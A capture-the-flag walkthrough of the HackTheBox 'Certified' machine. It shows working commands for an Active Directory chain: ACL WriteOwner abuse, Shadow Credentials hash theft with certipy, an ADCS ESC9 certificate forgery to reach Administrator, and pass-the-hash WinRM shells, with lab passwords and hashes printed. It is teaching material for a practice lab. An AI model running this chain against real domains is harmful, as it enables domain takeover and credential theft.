---
title: HackTheBox | Certified
description: Writeup of the medium-rated Windows Active Directory machine Certified from HackTheBox, chaining ACL abuse, Shadow Credentials and ADCS ESC9.
date: 2024-11-17 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, ADCS, ESC9, WriteOwner, Shadow Credentials, GenericAll, certipy, BloodHound, Kerberos]
image:
  path: /assets/img/ad-certified/certified.webp
---

<div class="writeup medium" markdown="1">

> **Certified** is a medium-rated Windows Active Directory machine on HackTheBox, given as an assumed breach with the test account `judith.mader` / `judith09`. It's a pure ACL-to-ADCS chain: judith has `WriteOwner` over the `Management` group, which has `GenericWrite` over `management_svc`. I abuse that to add a Shadow Credential and recover `management_svc`, who has `GenericAll` over `ca_operator`. Finally, an **ADCS ESC9** misconfiguration lets me swap `ca_operator`'s UPN to `Administrator`, enroll a certificate, and authenticate as the domain Administrator.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC01.certified.htb</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Medium</span></div>
  <div><span class="k">Given creds</span><span class="v">judith.mader (assumed breach)</span></div>
  <div><span class="k">Key path</span><span class="v">WriteOwner → Shadow Creds → ADCS ESC9</span></div>
</div>

## Reconnaissance

### Port scan

Scanning all ports, then a service/version scan on the open ones:

```bash
$ nmap -p- -T4 10.10.11.41
$ nmap -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,... -sC -sV -oN nmap.txt 10.10.11.41
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb)
445/tcp   open  microsoft-ds
636/tcp   open  ssl/ldap      ... commonName=DC01.certified.htb
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
5985/tcp  open  http          (WinRM)
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC01; OS: Windows
```

This is a **domain controller** (`DC01.certified.htb`, domain `certified.htb`). The LDAPs certificate confirms the hostname. The box is an assumed breach, so I start with the given test account `judith.mader` / `judith09`.

### SMB enumeration

The DC is Windows Server 2019 (Build 17763), 64-bit, SMB signing enabled, and SMBv1 is turned off. With judith's credentials the accessible shares are just the defaults:

![Accessible SMB shares](/assets/img/ad-certified/01-shares.webp)
_Only the default shares are available._

Enumerating users:

```text
Administrator
judith.mader
management_svc
ca_operator
alexander.huges
harry.wilson
gregory.cameron
```

![Domain users](/assets/img/ad-certified/02-users.webp)
_The domain's user accounts._

More detail on the users:

![User information](/assets/img/ad-certified/03-users-info.webp)
_Attributes on the domain users._

The password policy has a 7-character minimum and, importantly, **no account lockout threshold**, so anything crackable is fair game:

![Password policy](/assets/img/ad-certified/04-pass-policy.webp)
_No account lockout threshold._

### Kerberos

First the two usual Kerberos checks.

**AS-REP Roasting:** none of the accounts has pre-authentication disabled:

```bash
$ impacket-GetNPUsers -usersfile users.txt -format hashcat -dc-ip 10.10.11.41 certified.htb/judith.mader
# [-] User ... doesn't have UF_DONT_REQUIRE_PREAUTH set   (for every user)
```

**Kerberoasting:** `management_svc` has an SPN (`certified.htb/management_svc.DC01`), so it is Kerberoastable:

```bash
$ impacket-GetUserSPNs -dc-ip 10.10.11.41 certified.htb/judith.mader
```

![management_svc is Kerberoastable](/assets/img/ad-certified/05-kerberoast-spn.webp)
_`management_svc` has an SPN set._

I requested the service ticket, but it does not crack against rockyou. So Kerberoasting is a hint that `management_svc` matters, but not the way in on its own:

```bash
$ impacket-GetUserSPNs -dc-ip 10.10.11.41 -request certified.htb/judith.mader
$ hashcat -m 13100 ST.txt /usr/share/wordlists/rockyou.txt     # no luck
```

![Requesting the service ticket](/assets/img/ad-certified/06-kerberoast-request.webp)
_The ticket is requested but doesn't crack, so I turn to BloodHound._

## ACL abuse

### Mapping the path with BloodHound

I collected the graph as judith:

```bash
$ python3 bloodhound.py -d certified.htb -c All --zip -dc dc01.certified.htb -u judith.mader -p judith09
```

![BloodHound collection](/assets/img/ad-certified/07-bloodhound.webp)
_Collecting domain data as `judith.mader`._

The analysis lays out the whole chain:

1. `judith.mader` has **WriteOwner** over the `Management` group.
2. Members of `Management` have **GenericWrite** over `management_svc` (the Kerberoastable account).
3. `management_svc` is in **Remote Management Users**, so owning it means a WinRM foothold.
4. `management_svc` has **GenericAll** over `ca_operator`.

![BloodHound analysis](/assets/img/ad-certified/08-bh-analysis.webp)
_The ACL chain from judith all the way to ca_operator._

### Abusing WriteOwner

To turn `WriteOwner` over `Management` into membership, I go in three steps. The relevant SIDs:

- `judith.mader` : `S-1-5-21-729746778-2675978091-3820388244-1103`
- `Management` group : `S-1-5-21-729746778-2675978091-3820388244-1104`

**1. Take ownership.** I first read the current owner, then set judith as the owner of the group:

```bash
$ impacket-owneredit -action read  -target "Management" certified.htb/judith.mader:judith09
$ impacket-owneredit -action write -new-owner judith.mader -target "Management" certified.htb/judith.mader:judith09
```

![owneredit sets judith as owner](/assets/img/ad-certified/09-owneredit.webp)
_Reading, then setting, the owner of the Management group._

**2. Grant rights.** As the owner I can rewrite the group's DACL, giving judith full control (write-members) over `Management`:

```bash
$ impacket-dacledit -action write -rights FullControl -principal judith.mader -target "Management" certified.htb/judith.mader:judith09
# [*] DACL backed up to dacledit-...bak
# [*] DACL modified successfully!
```

![dacledit grants FullControl](/assets/img/ad-certified/10-dacledit.webp)
_Writing a full-control ACE for judith on the group._

**3. Add member.** With write-members, I add judith to `Management`:

```bash
$ net rpc group addmem "Management" "judith.mader" -U "certified.htb/judith.mader%judith09" -S 10.10.11.41
```

Verifying the membership took:

![Membership verification](/assets/img/ad-certified/11-addmem-1.webp)
_judith is now a member of Management._

![Membership verification](/assets/img/ad-certified/12-addmem-2.webp)
_Confirming the group membership._

## Foothold: management_svc

Now in `Management`, judith inherits `GenericWrite` over `management_svc`. The Kerberoast didn't crack, so instead of going after the password I abuse the write access with **Shadow Credentials**: writing to the account's `msDS-KeyCredentialLink` lets me authenticate as it via PKINIT and pull its NT hash. `certipy shadow auto` does the whole dance (add key, authenticate, remove key):

```bash
$ certipy shadow auto -account management_svc -dc-ip 10.10.11.41 -u judith.mader@certified.htb -p judith09
```

![Shadow Credentials for management_svc](/assets/img/ad-certified/13-shadow-mgmtsvc.webp)
_`certipy shadow auto` recovers `management_svc`'s NT hash._

- **management_svc NT hash:** `a091c1832bcdd4677c28b5a6a1295584`

A quick check confirms the hash is valid over SMB and WinRM:

![Hash validated over SMB/WinRM](/assets/img/ad-certified/14-mgmtsvc-hash.webp)
_The recovered hash works for SMB and WinRM._

Since `management_svc` is in Remote Management Users, Pass-the-Hash over WinRM gives a shell:

```bash
$ evil-winrm -i certified.htb -u management_svc -H 'a091c1832bcdd4677c28b5a6a1295584'
```

![WinRM shell as management_svc](/assets/img/ad-certified/15-evilwinrm-mgmtsvc.webp)
_A shell as `management_svc`._

### GenericAll over ca_operator

`management_svc` has `GenericAll` over `ca_operator`, so the same Shadow Credentials trick gives that account's hash too:

```bash
$ certipy shadow auto -account ca_operator -dc-ip 10.10.11.41 -u management_svc@certified.htb -hashes 'a091c1832bcdd4677c28b5a6a1295584'
```

![Shadow Credentials for ca_operator](/assets/img/ad-certified/16-shadow-caoperator.webp)
_Recovering `ca_operator`'s NT hash (`b4b86f45...`)._

## Privilege Escalation: ADCS ESC9

### Enumeration

With `ca_operator`'s hash, I enumerate vulnerable certificate templates:

```bash
$ certipy find -u ca_operator -hashes 'b4b86f45c6018f1b664f70805f45d8f2' -dc-ip 10.10.11.41 -vulnerable -stdout
```

This flags the `CertifiedAuthentication` template as **ESC9** (the certificate has no security extension, so the issued cert maps by UPN rather than by SID):

![certipy flags ESC9](/assets/img/ad-certified/17-certipy-find-esc9.webp)
_The `CertifiedAuthentication` template is vulnerable to ESC9._

### Exploitation

The idea with ESC9: because `management_svc` has `GenericAll` over `ca_operator`, and `ca_operator` can enroll in the template, I change `ca_operator`'s UPN to `Administrator`, enroll a certificate (which now carries `Administrator` as its identity and has no SID binding to catch the mismatch), then revert the UPN.

**1. Set ca_operator's UPN to Administrator:**

```bash
$ certipy account update -username management_svc -hashes 'a091c1832bcdd4677c28b5a6a1295584' -dc-ip 10.10.11.41 -user ca_operator -upn Administrator
```

![Setting the UPN to Administrator](/assets/img/ad-certified/18-upn-admin.webp)
_Changing `ca_operator`'s UPN to `Administrator`._

> This doesn't violate any uniqueness constraint: the real `Administrator` account's userPrincipalName stays distinct, so setting `ca_operator`'s UPN to `Administrator` is allowed.
{: .prompt-tip }

**2. Request a certificate as ca_operator** from the vulnerable template (it will be issued for the Administrator identity):

```bash
$ certipy req -username ca_operator@certified.htb -hashes 'b4b86f45c6018f1b664f70805f45d8f2' -ca 'certified-DC01-CA' -template 'CertifiedAuthentication' -dc-ip 10.10.11.41
```

![Requesting the certificate](/assets/img/ad-certified/19-req-cert.webp)
_Enrolling a certificate as the renamed account._

**3. Revert ca_operator's UPN** to its original value, so authentication maps cleanly:

```bash
$ certipy account update -username management_svc -hashes 'a091c1832bcdd4677c28b5a6a1295584' -dc-ip 10.10.11.41 -user ca_operator -upn ca_operator@certified.htb
```

![Reverting the UPN](/assets/img/ad-certified/20-revert-upn.webp)
_Restoring `ca_operator`'s original UPN._

**4. Authenticate with the certificate**, which returns the Administrator NT hash:

```bash
$ certipy auth -pfx administrator.pfx -domain certified.htb
```

![Administrator NT hash via certipy auth](/assets/img/ad-certified/21-certipy-auth-adminhash.webp)
_The certificate authenticates as Administrator and yields the NT hash._

## Objective: Administrator

A final check shows the hash is valid over SMB and WinRM:

![Administrator hash validated](/assets/img/ad-certified/22-admin-check.webp)
_The Administrator hash works over SMB and WinRM._

```bash
$ evil-winrm -i certified.htb -u Administrator -H '<admin-nt-hash>'
```

![Shell as Administrator](/assets/img/ad-certified/23-evilwinrm-admin.webp)
_WinRM shell as Administrator on DC01._

## Attack chain

From the given foothold to domain takeover:

1. Enumerated the domain as `judith.mader` (assumed breach); found `management_svc` Kerberoastable but uncrackable, so I pivoted to BloodHound.
2. Abused `WriteOwner` over `Management`: took ownership, wrote a full-control ACE, and added judith to the group.
3. As a Management member, used the group's `GenericWrite` over `management_svc` to add a Shadow Credential, recovered its NT hash, and logged in over WinRM.
4. Used `management_svc`'s `GenericAll` over `ca_operator` for another Shadow Credential.
5. Exploited ADCS **ESC9**: set `ca_operator`'s UPN to Administrator, enrolled a certificate, and reverted the UPN.
6. Authenticated with the certificate for the Administrator hash and logged in over WinRM.

![Certified attack path from judith to domain takeover](/assets/img/ad-certified/certified-attack-chain.svg)
_The full path, from the judith foothold to Administrator._

## Key takeaways

What this box is really teaching:

- WriteOwner is full control in disguise. Owning a group lets you rewrite its DACL and add yourself, inheriting every right the group holds.
- Shadow Credentials beat uncrackable hashes. `GenericWrite`/`GenericAll` over an account plus `msDS-KeyCredentialLink` gives its hash through PKINIT, no cracking needed.
- ADCS templates are domain-takeover surface. ESC9 (no security extension) plus control of an enrollee's UPN lets you mint a certificate for any user, Administrator included.
- Chain the small edges. No single misconfiguration here was game over, but WriteOwner → Shadow Creds → GenericAll → ESC9 walked straight to Domain Admin.

</div>
